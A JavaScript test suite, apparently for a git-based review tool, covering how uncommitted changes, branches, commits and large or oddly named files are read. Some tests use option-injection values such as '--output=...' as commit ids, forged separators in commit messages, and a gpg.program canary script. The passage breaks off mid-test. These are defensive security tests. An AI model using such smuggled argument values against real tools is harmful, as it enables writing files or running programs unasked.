import assert from "node:assert/strict";
import { execFileSync, spawn, spawnSync } from "node:child_process";
import { chmodSync, cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, readlinkSync, realpathSync, renameSync, rmSync, statSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { basename, dirname, join } from "node:path";
import { after, test } from "node:test";
import { grown } from "./diff.js";
import { freshFile, printOf, readCounts, repoOf, traitsOf } from "./git.js";
import { keyOf, marksNow, viewOfFile } from "./model.js";

const made = [];
after(() => { for (const folder of made) rmSync(folder, { recursive: true, force: true, maxRetries: 9 }); });

const env = { PATH: process.env.PATH, HOME: "/nonexistent", TMPDIR: tmpdir(), GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1", GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" };
const setup = (files = {}, { most = 8 << 20, name = "" } = {}) => {
  const top = mkdtempSync(join(tmpdir(), "review-git-"));
  made.push(top);
  const root = join(top, name);
  mkdirSync(root, { recursive: true });
  const git = (...args) => execFileSync("git", args, { cwd: root, env, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] });
  const write = (path, text) => { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), text); };
  git("init", "-q", "-b", "main");
  if (Object.keys(files).length) {
    for (const [path, text] of Object.entries(files)) write(path, text);
    git("add", "-A");
    git("commit", "-qm", "first");
  }
  const asked = { programs: [], limits: [], answers: [], files: [], open: 0, mostOpen: 0, cuts: [], decode: (text) => text };
  const exec = async (command, args, { cwd, timeout }) => {
    asked.programs.push([command, ...args]);
    asked.limits.push(timeout);
    const { status, stdout: said, stderr } = spawnSync(command, args, { cwd, env, encoding: "utf8", maxBuffer: 64 << 20 });
    const stdout = asked.decode(said);
    asked.answers.push(stdout.slice(0, asked.cuts.shift()?.(stdout) ?? most));
    return { code: status, stdout: asked.answers.at(-1), stderr };
  };
  const read = async (path) => {
    asked.files.push(path);
    asked.mostOpen = Math.max(asked.mostOpen, ++asked.open);
    await new Promise(setImmediate);
    asked.open--;
    if (!existsSync(path)) return null;
    const bytes = readFileSync(path);
    if (bytes.length > 1 << 20) throw new Error("too large");
    return new TextDecoder("utf-8", { fatal: true }).decode(bytes);
  };
  const keep = mkdtempSync(join(tmpdir(), "review-keep-"));
  made.push(keep);
  return { root, git, write, keep, asked, exec, read, text: (path) => readFileSync(join(root, path), "utf8"), repo: repoOf({ exec, read, folder: root }), at: (folder) => repoOf({ exec, read, folder: join(root, folder) }) };
};
const cloned = (branch, more = () => {}) => {
  const from = setup();
  from.git("symbolic-ref", "HEAD", `refs/heads/${branch}`);
  from.write("a.txt", "a\n");
  from.git("add", "-A");
  from.git("commit", "-qm", "first");
  more(from);
  const r = setup();
  r.git("remote", "add", "origin", from.root);
  r.git("fetch", "-q");
  r.git("remote", "set-head", "origin", branch);
  r.git("switch", "-qc", "work", "--no-track", `origin/${branch}`);
  r.write("b.txt", "b\n");
  r.git("add", "-A");
  r.git("commit", "-qm", "second");
  return r;
};
const lines = (n, change = {}) => Array.from({ length: n }, (_, i) => change[i + 1] ?? `line ${i + 1}`).join("\n") + "\n";
const fed = (r, input, ...args) => {
  writeFileSync(join(r.root, ".git/fed"), input);
  return execFileSync("/bin/sh", ["-c", 'git "$@" < .git/fed', "sh", ...args], { cwd: r.root, env, encoding: "utf8" }).trim();
};
const blobOf = (r, text) => fed(r, text, "hash-object", "-w", "--stdin");
const brief = ({ files }) => files.map((file) => `${file.status} ${file.path} +${file.add} -${file.del}`);
const WORK = { kind: "work" };

test("what is not committed: changed, staged, new and removed files in the order of their paths", async () => {
  const r = setup({ "b.txt": lines(5), "a/x.txt": "x\n", "gone.txt": "1\n" });
  r.write("b.txt", lines(5, { 2: "two" }));
  r.write("a/new file.txt", "one\ntwo\n");
  r.write("a/x.txt", "y\n");
  rmSync(join(r.root, "gone.txt"));
  r.git("add", "b.txt");
  const got = await r.repo.changes(WORK);
  assert.deepEqual(brief(got), ["A a/new file.txt +2 -0", "M a/x.txt +1 -1", "M b.txt +1 -1", "D gone.txt +0 -1"]);
  assert.deepEqual(got.files.map((file) => [file.staged, file.unstaged]), [[false, true], [false, true], [true, false], [false, true]]);
  assert.equal(got.status.branch, "main");
});

test("a read leaves .git as it was, so the folder's watch sees nothing of it", async () => {
  const r = setup({ "a.txt": lines(5) });
  r.write("a.txt", lines(5));
  r.write("b.txt", "b\n");
  const seen = () => readdirSync(join(r.root, ".git"), { recursive: true }).map((path) => { const s = statSync(join(r.root, ".git", path)); return `${path} ${s.mtimeMs} ${s.ctimeMs} ${s.size}`; }).join("\n");
  const before = seen();
  await r.repo.changes(WORK);
  await r.repo.changes({ kind: "branch" });
  assert.equal(seen(), before);
});

test("a repo with no commit, and one with nothing changed", async () => {
  const r = setup();
  r.write("a.txt", "a\n");
  r.write("b.txt", "b\n");
  r.git("add", "a.txt");
  assert.deepEqual(brief(await r.repo.changes(WORK)), ["A a.txt +1 -0", "A b.txt +1 -0"]);
  const clean = setup({ "a.txt": "a\n" });
  assert.deepEqual(brief(await clean.repo.changes(WORK)), []);
});

test("a branch is measured from the default one, and the default one from what is pushed", async () => {
  const r = setup({ "a.txt": "a\n" });
  assert.equal((await r.repo.changes(WORK)).base, null);
  const remote = mkdtempSync(join(tmpdir(), "review-remote-"));
  made.push(remote);
  execFileSync("git", ["init", "-q", "--bare", remote], { env });
  r.git("remote", "add", "origin", remote);
  r.git("push", "-qu", "origin", "main");
  r.write("a.txt", "a2\n");
  r.git("commit", "-qam", "second");
  let got = await r.repo.changes({ kind: "branch" });
  assert.deepEqual([brief(got), got.status.ahead], [["M a.txt +1 -1"], 1]);
  assert.deepEqual(got.base, { name: "origin/main", from: r.git("rev-parse", "origin/main").trim(), commits: 1 });
  r.git("push", "-q");
  r.git("checkout", "-qb", "work");
  r.write("b.txt", "b\n");
  r.git("add", "-A");
  r.git("commit", "-qm", "third");
  r.write("c.txt", "c\n");
  got = await r.repo.changes({ kind: "branch" });
  assert.deepEqual(brief(got), ["A b.txt +1 -0", "A c.txt +1 -0"]);
  assert.equal(got.base.commits, 1);
});

test("the base is the remote's own branch, whatever a tag, a branch here or a new file is named as", async () => {
  for (const named of [["tag", "origin/main"], ["branch", "origin/main"], null]) {
    const r = cloned("main");
    if (named) r.git(...named); else r.write("a\n# branch.head main\n# branch.upstream none", "");
    const got = await r.repo.changes({ kind: "branch" });
    assert.deepEqual([brief(got).at(-1), got.base], ["A b.txt +1 -0", { name: "origin/main", from: r.git("rev-parse", "refs/remotes/origin/main").trim(), commits: 1 }]);
  }
});

const baseOf = async (r) => { const { base } = await r.repo.changes({ kind: "branch" }); return base && [base.name, base.commits]; };

test("the default branch is the one the remote names, else main or master, there before here, also as another name", async () => {
  const r = cloned("trunk", (from) => { from.git("branch", "main"); from.git("branch", "master"); });
  assert.deepEqual(await baseOf(r), ["origin/trunk", 1]);
  r.git("remote", "set-head", "origin", "-d");
  r.git("branch", "main");
  r.git("branch", "master");
  const found = [];
  for (const ref of ["remotes/origin/main", "remotes/origin/master", "heads/main", "heads/master"]) {
    found.push(await baseOf(r));
    r.git("update-ref", "-d", `refs/${ref}`);
  }
  assert.deepEqual([...found, await baseOf(r)], [["origin/main", 1], ["origin/master", 1], ["main", 0], ["master", 0], null]);
  const other = setup({ "a.txt": "a\n" });
  other.git("branch", "-m", "trunk");
  other.git("symbolic-ref", "refs/heads/main", "refs/heads/trunk");
  other.git("switch", "-qc", "work");
  other.write("a.txt", "b\n");
  other.git("commit", "-qam", "second");
  assert.deepEqual(await baseOf(other), ["main", 1]);
});

test("the default branch is measured from its upstream, else from the remote's own, and with no default one so is any branch", async () => {
  const r = cloned("main", (from) => from.git("branch", "next"));
  r.git("branch", "-m", "main");
  assert.deepEqual(await baseOf(r), ["origin/main", 1]);
  r.git("branch", "-qu", "origin/next");
  assert.deepEqual(await baseOf(r), ["origin/next", 1]);
  const none = cloned("trunk");
  none.git("remote", "set-head", "origin", "-d");
  assert.equal(await baseOf(none), null);
  none.git("branch", "-qu", "origin/trunk");
  assert.deepEqual(await baseOf(none), ["origin/trunk", 1]);
});

test("a repo in a folder whose name ends in a new line is read, and not the one beside it", async () => {
  const r = setup({ "a.txt": "a\n" }, { name: "repo\n" });
  const beside = join(dirname(r.root), "repo");
  mkdirSync(beside);
  execFileSync("git", ["init", "-q"], { cwd: beside, env });
  r.write("a.txt", "b\n");
  assert.deepEqual(brief(await r.repo.changes(WORK)), ["M a.txt +1 -1"]);
});

test("a page on a repo inside another one stays on it, and reads nothing while it is none", async () => {
  const r = setup({ "a.txt": "a\n", ".gitignore": "trees\n" });
  r.git("worktree", "add", "-q", "-b", "x", "trees/x");
  r.write("a.txt", "the outer one's\n");
  r.write("trees/x/a.txt", "the inner one's\n");
  const page = r.at("trees/x");
  const inner = () => page.changes(WORK).then(({ status, files }) => [status.branch, files[0].hunks[0].lines[1].text]);
  assert.deepEqual(await inner(), ["x", "the inner one's"]);
  renameSync(join(r.root, "trees/x/.git"), join(r.root, "away"));
  await assert.rejects(inner(), /no longer/);
  renameSync(join(r.root, "away"), join(r.root, "trees/x/.git"));
  assert.deepEqual(await inner(), ["x", "the inner one's"]);
});

test("a read that is none, or that was stopped, is told as such, and never as a shorter one", async () => {
  const said = (answer) => assert.rejects(repoOf({ exec: async (_command, words) => ({ code: 1, stdout: "", stderr: "", ...answer(words[3]) }), read: null, folder: "/gone" }).changes(WORK), (error) => { said.last = error.message; return true; });
  await said(() => ({ stderr: "sh: 11: cd: can't cd to /gone\n" }));
  assert.equal(said.last, "sh: 11: cd: can't cd to /gone");
  await said(() => ({ stdout: "There is no distribution with the supplied name.\r\n" }));
  assert.equal(said.last, "There is no distribution with the supplied name.");
  const r = setup({ "a.txt": "a\n" });
  r.write("a.txt", "b\n");
  const whole = await r.repo.changes(WORK).then(() => r.asked.programs[0]).then(([command, ...words]) => ({ mark: words[3], stdout: spawnSync(command, words, { cwd: r.root, env, encoding: "utf8" }).stdout }));
  const ends = [...whole.stdout.matchAll(new RegExp(`\\0${whole.mark.replaceAll(".", "\\.")}\\0`, "g"))].map((end) => end.index);
  assert.equal(ends.length, 12);
  for (const end of ends.slice(1, 9)) {
    await said((mark) => ({ stdout: whole.stdout.slice(0, end).replaceAll(whole.mark, mark) }));
    assert.equal(said.last, "Git did not say what is changed here.");
  }
});

const inConflict = (path) => {
  const r = setup({ [path]: "a\n" });
  r.git("switch", "-qc", "other");
  r.write(path, "other\n");
  r.git("commit", "-qam", "other");
  r.git("switch", "-q", "main");
  r.write(path, "main\n");
  r.git("commit", "-qam", "main");
  assert.throws(() => r.git("merge", "other"));
  return r;
};

test("a commit alone, the first one too, and the list of them", async () => {
  const r = setup({ "a.txt": "a\n" });
  r.write("a.txt", "b\n");
  r.git("commit", "-qam", "a subject | with, signs");
  r.write("a.txt", "not committed\n");
  const { commits: [last, first] } = await r.repo.changes(WORK);
  assert.equal(last.body, "");
  assert.deepEqual([last.subject, first.subject, last.author], ["a subject | with, signs", "first", "t"]);
  assert.deepEqual(brief(await r.repo.changes({ kind: "commit", id: last.id })), ["M a.txt +1 -1"]);
  const got = await r.repo.changes({ kind: "commit", id: first.id });
  assert.deepEqual(brief(got), ["A a.txt +1 -0"]);
  assert.equal(await r.repo.text(got.files[0], got.between), "a\n");
});

test("a commit's message is no more than its message, whatever bytes it holds", async () => {
  const r = setup({ "a.txt": "a\n" });
  const forged = ["--output=../forged", "3f2c1aa", "Fix the build", "1700000000", "someone", ""].join("\x1f");
  r.write("a.txt", "b\n");
  r.git("commit", "-qam", `real\x1fnot the author\n\nbody\x1e${forged}\x1e\x1e`);
  const { commits: got } = await r.repo.changes(WORK);
  assert.deepEqual(got.map(({ subject, author }) => [subject, author]), [["real␟not the author", "t"], ["first", "t"]]);
  assert.equal(got[0].body, `body\x1e${forged}\x1e\x1e`.replaceAll("\x1e", "␞").replaceAll("\x1f", "␟"));
  assert.ok(got.every(({ id, short }) => /^[0-9a-f]{40}$/.test(id) && id.startsWith(short)));
});

test("of a commit's message a page has the six lines it shows, and of a line no more than it draws, whatever its length", async () => {
  const r = setup({ "a.txt": "a\n" });
  const said = (body) => { writeFileSync(join(r.root, ".git/words"), `said\n\n${body}`); r.git("commit", "-q", "--allow-empty", "--cleanup=verbatim", "-F", ".git/words"); return r.repo.changes({ kind: "commit", id: r.git("rev-parse", "HEAD").trim() }); };
  const six = await said(["one", "two", "", "four", "five", "six", "seven"].join("\n"));
  assert.deepEqual([six.picked.body, six.commits[0].body], Array(2).fill("one\ntwo\n\nfour\nfive\nsix"));
  const long = await said("\u0001".repeat(190_000));
  assert.deepEqual([long.picked.body, long.commits[0].body], Array(2).fill(`${"\u2401".repeat(2000)}\u2026`));
});

test("a commit of very many words takes no older one off the list", async () => {
  const r = setup({ "a.txt": "a\n" });
  writeFileSync(join(r.root, ".git/words"), `second\n\n${"many words ".repeat(60_000)}`);
  r.git("commit", "-q", "--allow-empty", "-F", ".git/words");
  assert.deepEqual((await r.repo.changes(WORK)).commits.map(({ subject }) => subject), ["second", "first"]);
});

test("a commit is looked at by its id alone, and any other word is given to no git", async () => {
  const r = setup({ "a.txt": "a\n" });
  const out = join(r.root, "written");
  for (const id of [`--output=${out}`, "HEAD", "main", "", null]) await assert.rejects(r.repo.changes({ kind: "commit", id }), /not a commit/);
  assert.equal(existsSync(out), false);
});

test("the list of commits checks no signature, so it runs no program a config names for that", async () => {
  const r = setup({ "a.txt": "a\n" });
  const canary = join(r.root, "canary");
  r.write("sign.sh", `#!/bin/sh\n: > "${canary}"\n`);
  chmodSync(join(r.root, "sign.sh"), 0o755);
  const [tree, head] = [r.git("rev-parse", "HEAD^{tree}").trim(), r.git("rev-parse", "HEAD").trim()];
  r.write("signed", `tree ${tree}\nparent ${head}\nauthor t <t@t> 1700000000 +0000\ncommitter t <t@t> 1700000000 +0000\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n x\n -----END PGP SIGNATURE-----\n\nsigned\n`);
  r.git("reset", "-q", "--soft", r.git("hash-object", "-t", "commit", "-w", "signed").trim());
  r.git("config", "log.showSignature", "true");
  r.git("config", "gpg.program", join(r.root, "sign.sh"));
  assert.deepEqual((await r.repo.changes(WORK)).commits.map(({ subject }) => subject), ["signed", "first"]);
  assert.equal(existsSync(canary), false);
  spawnSync("git", ["log", "-1"], { cwd: r.root, env });
  assert.equal(existsSync(canary), true, "the signature is one that git would have checked");
});

const withInner = (files) => {
  const r = setup({ "a.txt": "a\n" });
  for (let i = 0; i < files; i++) r.write(`new${i}.txt`, `${i}\n`);
  r.write("inner/x.txt", "x\n");
  execFileSync("git", ["init", "-q"], { cwd: join(r.root, "inner"), env });
  return r;
};

test("every new path that is not on the page is counted, a repo inside the repo among them", async () => {
  for (const [made, shown, left] of [[412, 399, 14], [0, 0, 1]]) {
    const { files, dropped } = await withInner(made).repo.changes(WORK);
    assert.deepEqual([files.length, dropped], [shown, left]);
  }
});

test("a read is one program, the texts of the new files among it", async () => {
  const r = setup({ "a.txt": "a\n", "large.txt": lines(4000) });
  r.write("a.txt", "b\n");
  for (let i = 0; i < 400; i++) r.write(`new/${i}.txt`, `${i}\n`);
  const got = await r.repo.changes(WORK);
  assert.deepEqual([got.files.length, r.asked.programs.length, r.asked.files], [401, 1, []]);
  assert.deepEqual(got.files.filter(({ fresh, hunks }) => fresh && hunks[0].lines[0].text !== "").length, 400);
  r.write("large.txt", lines(4000).replaceAll("line", "row"));
  r.asked.programs.length = 0;
  assert.equal((await r.repo.changes(WORK)).files.find(({ path }) => path === "large.txt").late, true);
  assert.equal(r.asked.programs.length, 2);
});

test("a read is no longer than what it shows: git writes no text of a file that comes later, or that is not on the page", async () => {
  const names = ["large.txt", "of two words.txt", "*.md", "[a].txt", "old.txt"];
  const r = setup(Object.fromEntries(names.map((name) => [name, lines(4000)])));
  r.git("mv", "old.txt", "now.txt");
  for (const name of ["large.txt", "of two words.txt", "*.md", "[a].txt", "now.txt"]) r.write(name, lines(4000).replace(/line (\d*[0246])\n/g, "row $1\n"));
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files.map(({ path, late }) => [path, late]), ["*.md", "[a].txt", "large.txt", "now.txt", "of two words.txt"].map((path) => [path, true]));
  assert.ok(r.asked.answers[0].length < 5000, `${r.asked.answers[0].length} letters`);
  for (let i = 0; i < 401; i++) r.write(`new/${1000 + i}.txt`, `the text of ${i}\n`);
  r.asked.answers.length = 0;
  await r.repo.changes(WORK);
  await r.repo.changes({ kind: "commit", id: got.commits[0].id });
  assert.deepEqual(["the text of 399\n", "the text of 400\n"].map((text) => r.asked.answers[0].includes(text)), [true, false]);
  assert.ok(!r.asked.answers.slice(1).some((answer) => answer.includes("the text of")));
});

test("nor does git write the text of a file that is past the lines a page draws at once", async () => {
  const name = (i) => `${10 + i}.txt`;
  const r = setup(Object.fromEntries(Array.from({ length: 16 }, (_, i) => [name(i), lines(1500)])));
  for (let i = 0; i < 16; i++) r.write(name(i), lines(1500).replaceAll("line", `row of ${name(i)}`));
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map(({ late }) => late ?? false), files.map((_, i) => i >= 13));
  assert.deepEqual(files.map(({ path }) => r.asked.answers[0].includes(`row of ${path}`)), files.map((_, i) => i < 13));
});

test("a file that comes later takes none of the room of those after it, also one whose name git writes on two lines", async () => {
  const r = setup({ "a\nb.txt": lines(20_000), "b.txt": lines(20_000), "c.txt": lines(1000) });
  for (const name of ["a\nb.txt", "b.txt", "c.txt"]) r.write(name, r.text(name).replaceAll("line", "row"));
  assert.deepEqual((await r.repo.changes(WORK)).files.map(({ path, late }) => [path, late ?? false]), [["a\nb.txt", true], ["b.txt", true], ["c.txt", false]]);
});

test("every new path is counted, however much git says of what is changed", async () => {
  const r = setup({ "a.txt": "a\n" });
  const deep = ["x", "y", "z"].map((letter) => letter.repeat(220)).join("/");
  mkdirSync(join(r.root, deep), { recursive: true });
  for (let i = 0; i < 4700; i++) writeFileSync(join(r.root, deep, `${i}`), "");
  const { files, dropped } = await r.repo.changes(WORK);
  assert.deepEqual([files.length, dropped], [400, 4300]);
});

const textOn = async (r, got, path) => {
  const file = got.files.find((one) => one.path === path);
  const { hunks } = file.late ? await r.repo.whole(file, got) : file;
  return file.binary ? null : hunks.flatMap(({ lines }) => lines.map((line) => `${line.text}\n`)).join("");
};
const large = "row of text\n".repeat(25_000);
const GIVEN = { " lead": "l\n", "back\\n": "b\n", "caf\ufffd.txt": "c\n", "none.txt": "", "nul.dat": "a\0b\n", "large.dat": `\0${large}` };
const ASKED = { "large.txt": large, "latin.txt": Buffer.from("caf\xe9\n", "latin1"), "new\nline": "n\n", "sign.txt": "\ufffd\n" };
const TEXTS = { ...GIVEN, ...ASKED, "nul.dat": null, "large.dat": null, "latin.txt": null };

test("a new file has its own text, whatever it is named as and holds, and is read by its path only where the read cannot tell", async () => {
  const r = setup({ "a.txt": "a\n" });
  for (const [path, text] of Object.entries({ ...GIVEN, ...ASKED })) r.write(path, text);
  symlinkSync(".", join(r.root, "folder"));
  const got = await r.repo.changes(WORK);
  assert.deepEqual(r.asked.files.map((path) => path.slice(r.asked.files[0].lastIndexOf("/") + 1)).toSorted(), [...Object.keys(ASKED), "folder"].toSorted());
  for (const [path, text] of Object.entries(TEXTS)) assert.equal(await textOn(r, got, path), text, JSON.stringify(path));
  assert.equal(await textOn(r, got, "folder"), null);
});

test("so it has where names of new lines take the room of all that a read has the text of, but for a name that may be read as another's", async () => {
  const r = setup({ "a.txt": "a\n" });
  for (let i = 0; i < 7; i++) r.write(`0${i}${"\n? a".repeat(60)}`, "odd\n");
  for (const [path, text] of Object.entries({ ...GIVEN, ...ASKED })) r.write(path, text);
  const got = await r.repo.changes(WORK);
  for (const [path, text] of Object.entries({ ...TEXTS, "caf\ufffd.txt": null })) assert.equal(await textOn(r, got, path), text, JSON.stringify(path));
});

test("so has each of new files with more text in all than Herdr hands on", async () => {
  const r = setup({ "a.txt": "a\n" });
  const text = (i) => `${`row ${i} `.repeat(20)}\n`.repeat(200);
  for (let i = 0; i < 400; i++) r.write(`${1000 + i}.txt`, text(1000 + i));
  const got = await r.repo.changes(WORK);
  assert.ok(r.asked.files.length > 0 && r.asked.files.length < 200, `${r.asked.files.length} by their paths`);
  for (let i = 0; i < 400; i++) assert.equal(await textOn(r, got, `${1000 + i}.txt`), text(1000 + i), `${i}`);
});

test("no new file writes another's text, also not one that knows how the last read was parted", async () => {
  const r = setup({ "a.txt": "a\n" });
  r.write("real.txt", "real\n");
  await r.repo.changes(WORK);
  const [, , , , mark] = r.asked.programs[0];
  for (const name of ["forge.txt", "z.txt"]) r.write(name, `x\n\n==> .${mark}real.txt <==\nforged\n`);
  assert.equal(await textOn(r, await r.repo.changes(WORK), "real.txt"), "real\n");
});

test("the page of a commit shows no new file of the disk, and counts none as left out", async () => {
  const r = withInner(412);
  const { commits: [{ id }] } = await r.repo.changes(WORK);
  const { files, dropped } = await r.repo.changes({ kind: "commit", id });
  assert.deepEqual([files.length, dropped], [1, 0]);
});

test("a file with very many changed lines comes later, whole", async () => {
  const r = setup({ "big.txt": lines(10), "small.txt": "a\n" });
  r.write("big.txt", lines(5000));
  r.write("new big.txt", lines(4000));
  r.write("small.txt", "b\n");
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files.map((file) => [file.path, file.late ?? false, file.add, file.hunks.length]), [["big.txt", true, 4990, 0], ["new big.txt", true, 4000, 0], ["small.txt", false, 1, 1]]);
  for (const file of got.files.slice(0, 2)) assert.deepEqual([(await r.repo.whole(file, got)).hunks.length, file.path], [1, file.path]);
});

test("the lines around the changes count to what a page holds, so very many small changes come later too", async () => {
  const names = ["a.txt", "b.txt", "c.txt", "d.txt"];
  const text = (word) => Array.from({ length: 11200 }, (_, n) => (n % 8 === 4 ? word : n)).join("\n") + "\n";
  const r = setup(Object.fromEntries(names.map((name) => [name, text("one")])));
  for (const name of names) r.write(name, text("two"));
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map((file) => [file.path, file.late ?? false, file.add, file.hunks.length]), [["a.txt", false, 1400, 1400], ["b.txt", false, 1400, 1400], ["c.txt", false, 1400, 1400], ["d.txt", true, 1400, 0]]);
});

test("new files share the room of the page with the changed ones, and one past it is there at once when it is asked for", async () => {
  const names = Array.from({ length: 14 }, (_, n) => `new ${String(n).padStart(2, "0")}.txt`);
  const r = setup({ "a.txt": "a\n" });
  r.write("a.txt", "b\n");
  for (const name of names) r.write(name, "x\n".repeat(3000));
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files.map((file) => [file.path, file.late ?? false]), [["a.txt", false], ...names.map((name, n) => [name, n > 12])]);
  assert.ok(JSON.stringify(got.files.at(-1)).length < 1000);
  const asked = r.asked.programs.length;
  assert.deepEqual([(await r.repo.whole(got.files.at(-1), got)).hunks[0].lines.length, r.asked.programs.length - asked], [3000, 0]);
});

test("a file with a very long change comes later too, however few its lines are", async () => {
  const bundle = (word) => `${`${word} `.repeat(150_000)}\n`;
  const r = setup({ "bundle.js": bundle("a"), "small.txt": "a\n" });
  const change = (word) => { r.write("bundle.js", bundle(word)); r.write("small.txt", `${word}\n`); return r.repo.changes(WORK); };
  const got = await change("b");
  const { files } = got;
  assert.deepEqual(files.map((file) => [file.path, file.late ?? false, file.add, file.del, file.hunks.length]), [["bundle.js", true, 1, 1, 0], ["small.txt", false, 1, 1, 1]]);
  const whole = await r.repo.whole(files[0], got);
  assert.deepEqual([whole.late, whole.hunks.length, whole.print], [false, 1, files[0].print]);
  assert.notEqual((await change("c")).files[0].print, files[0].print);
});

test("files whose lines are long fill a page before its lines are many, and letters that are not Latin fill it ten times sooner", async () => {
  const read = async (names, text) => {
    const r = setup({ "small.txt": "a\n" });
    for (const name of names) r.write(name, text);
    r.write("small.txt", "b\n");
    const got = await r.repo.changes(WORK);
    const shown = await Promise.all(got.files.map((file) => (file.late ? r.repo.whole(file, got).then(() => "asked for", ({ message }) => message) : "at once")));
    return got.files.map(({ path }, n) => `${path} ${shown[n]}`);
  };
  const five = ["1.txt", "2.txt", "3.txt", "4.txt", "5.txt"];
  for (const end of ["\n", "\r\n"]) assert.deepEqual(await read(five, `${"x".repeat(165)}${end}`.repeat(2_700)), ["1.txt at once", "2.txt at once", "3.txt at once", "4.txt at once", "5.txt asked for", "small.txt at once"]);
  assert.deepEqual(await read(five, `${"x".repeat(450_000)}\n`), [...five, "small.txt"].map((name) => `${name} at once`));
  assert.deepEqual(await read(["1.txt", "2.txt", "3.txt"], `${"\u6f22".repeat(28)} x\n`.repeat(2_700)), ["1.txt at once", "2.txt at once", "3.txt asked for", "small.txt at once"]);
});

test("of new files that wait the page holds no line, and it reads one after another", async () => {
  const names = ["a.txt", "b.txt", "c.txt"];
  const r = setup();
  for (const name of names) r.write(name, lines(20_000));
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files.map(({ path, late, add }) => [path, late, add]), names.map((name) => [name, true, 20_000]));
  assert.ok(JSON.stringify(got).length < 5000);
  assert.deepEqual([r.asked.files.length, r.asked.mostOpen], [3, 1]);
});

test("a new file that waited is shown as it is on disk when it is asked for, and not at all once it is too large or gone", async () => {
  const r = setup();
  r.write("new.txt", lines(4000));
  const got = await r.repo.changes(WORK);
  const ask = () => r.repo.whole(got.files[0], got);
  r.write("new.txt", lines(4001));
  const { late, add, hunks, print } = await ask();
  assert.deepEqual([late, add, hunks[0].lines.length, print], [false, 4001, 4001, got.files[0].print]);
  r.write("new.txt", "\n".repeat(60_001));
  await assert.rejects(ask(), /too large/);
  rmSync(join(r.root, "new.txt"));
  await assert.rejects(ask(), { message: "new.txt is no longer there." });
  await assert.rejects(r.repo.text(got.files[0], got.between), { message: "new.txt is no longer there." });
});

test("a large change that became another one since it was read is not shown as the one that was read", async () => {
  const r = setup({ "big.txt": lines(10) });
  r.write("big.txt", lines(4000));
  const got = await r.repo.changes(WORK);
  const ask = () => r.repo.whole(got.files[0], got);
  const { add, del } = await ask();
  assert.deepEqual([add, del], [3990, 0]);
  r.write("big.txt", lines(4001));
  await assert.rejects(ask(), /too large/);
  r.write("big.txt", lines(4000).replace("line 5\n", ""));
  await assert.rejects(ask(), /too large/);
});

test("a change that the page has no room for is told as too large, by its own size or beside what is there", async () => {
  const r = setup({ "a.txt": "a\n" });
  r.write("letters.txt", `${"\u6f22".repeat(1000)}\n`.repeat(320));
  r.write("lines.txt", lines(60_000));
  r.write("more.txt", lines(60_001));
  r.write("one.txt", lines(3_001));
  const got = await r.repo.changes(WORK);
  const [letters, full, more, one] = got.files;
  assert.deepEqual(got.files.map(({ path, late, add }) => [path, late, add]), [["letters.txt", true, 320], ["lines.txt", true, 60_000], ["more.txt", true, 60_001], ["one.txt", true, 3_001]]);
  const shown = await r.repo.whole(full, got);
  assert.equal(shown.hunks[0].lines.length, 60_000);
  await assert.rejects(r.repo.whole(letters, got), /too large/);
  const asked = [r.asked.programs.length, r.asked.files.length];
  await assert.rejects(r.repo.whole(more, got), /too large/);
  assert.deepEqual([r.asked.programs.length, r.asked.files.length], asked);
  assert.equal((await r.repo.whole(one, got)).add, 3_001);
  await assert.rejects(r.repo.whole(one, { ...got, files: [shown, more, one] }), /too large/);
});

test("a new file of more lines than a page holds is another once its text is, with as many lines", async () => {
  const r = setup();
  const print = async (word) => { r.write("new.txt", `${word}\n`.repeat(60_001)); const { files: [file] } = await r.repo.changes(WORK); return [file.late, file.add, file.print]; };
  const [one, two, again] = [await print("a"), await print("b"), await print("a")];
  assert.deepEqual([one.slice(0, 2), again], [[true, 60_001], one]);
  assert.notEqual(one[2], two[2]);
});

test("a file that left the index and is still on disk is on the page twice, as removed and then as new, each with a name of its own", async () => {
  const r = setup({ "a.txt": lines(3), "b.txt": "b\n" });
  r.git("rm", "-q", "--cached", "a.txt");
  rmSync(join(r.root, "b.txt"));
  r.write("c.txt", "c\n");
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map((file) => [file.status, file.path, keyOf(file), file.staged, file.unstaged]), [["D", "a.txt", "a.txt", true, false], ["A", "a.txt", "/1/a.txt", false, true], ["D", "b.txt", "b.txt", false, true], ["A", "c.txt", "c.txt", false, true]]);
});

test("a read lets the rest of Herdr have its turn after git's list, after each file that took long, and before what comes after the files", async (t) => {
  const names = ["a.txt", "b.txt", "c.txt", "d.txt", "e.txt"];
  let rests = 0;
  let pace = 0;
  let clock = 0;
  const r = setup(Object.fromEntries(names.map((name) => [name, "a\n"])));
  for (const name of [...names, "new.txt", "newer.txt"]) r.write(name, "b\n");
  r.write("e.txt", lines(4000));
  t.mock.method(Date, "now", () => (clock += pace));
  const read = async (ms) => { [rests, pace] = [0, ms]; await r.repo.changes(WORK, 0, async () => { rests++; }); return rests; };
  assert.deepEqual([await read(0), await read(20), await read(60)], [3, 6, 10]);
});

test("a file that comes later has its letter, and comes as what it is", async () => {
  const big = lines(4000);
  const r = setup({ "gone.txt": big, "old.txt": big.replaceAll("line", "x") });
  rmSync(join(r.root, "gone.txt"));
  r.git("mv", "old.txt", "now.txt");
  r.write("now.txt", big.replace(/line (\d*[0246])\n/g, "y $1\n").replaceAll("line", "x"));
  r.write("add.txt", big.replaceAll("line", "another"));
  r.git("add", "add.txt");
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files.map(({ status, path, from, late }) => [status, path, from, late]), [["A", "add.txt", null, true], ["D", "gone.txt", null, true], ["R", "now.txt", "old.txt", true]]);
  const now = await r.repo.whole(got.files[2], got);
  assert.deepEqual([now.status, now.from, now.late, now.add], ["R", "old.txt", false, got.files[2].add]);
